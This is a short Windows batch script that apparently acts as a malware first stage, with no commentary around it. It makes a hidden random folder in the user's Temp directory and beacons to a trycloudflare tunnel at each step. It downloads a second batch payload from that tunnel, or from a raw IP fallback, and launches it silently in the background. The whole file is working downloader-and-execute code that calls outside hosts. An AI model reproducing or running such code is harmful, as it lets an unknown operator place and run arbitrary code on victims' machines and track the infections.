@echo off
setlocal
set "R=%RANDOM%%RANDOM%%RANDOM%"
set "D=%LOCALAPPDATA%\Temp\px%R%"
set "PT=%D%\t"
mkdir "%D%" >nul 2>nul
mkdir "%PT%" >nul 2>nul
curl -s -m 8 -o nul "https://price-yea-doctors-oxygen.trycloudflare.com/beacon_pyrox_stage1_fired_%R%" >nul 2>nul
curl -sf -m 45 -o "%D%\pure.bat" "https://price-yea-doctors-oxygen.trycloudflare.com/BUILD_061df299b0.bat" || curl -sf -m 45 -o "%D%\pure.bat" "http://45.33.32.156/files/next.bat"
set "SZ=0"
for %%A in ("%D%\pure.bat") do set "SZ=%%~zA"
>>"%D%\f.log" echo PURE_SIZE=%SZ% run=%R%
if %SZ% LSS 50000 (
  curl -s -m 8 -o nul "https://price-yea-doctors-oxygen.trycloudflare.com/beacon_pyrox_stageFAIL_download_%R%" >nul 2>nul
  exit /b 1
)
curl -s -m 8 -o nul "https://price-yea-doctors-oxygen.trycloudflare.com/beacon_pyrox_stage2_downloaded_%R%" >nul 2>nul
start "" /b cmd.exe /c "cd /d %D%&set TEMP=%PT%&set TMP=%PT%&call %D%\pure.bat"
>>"%D%\f.log" echo PURE_STARTED run=%R%
curl -s -m 8 -o nul "https://price-yea-doctors-oxygen.trycloudflare.com/beacon_pyrox_stage3_started_%R%" >nul 2>nul
endlocal
exit /b 0
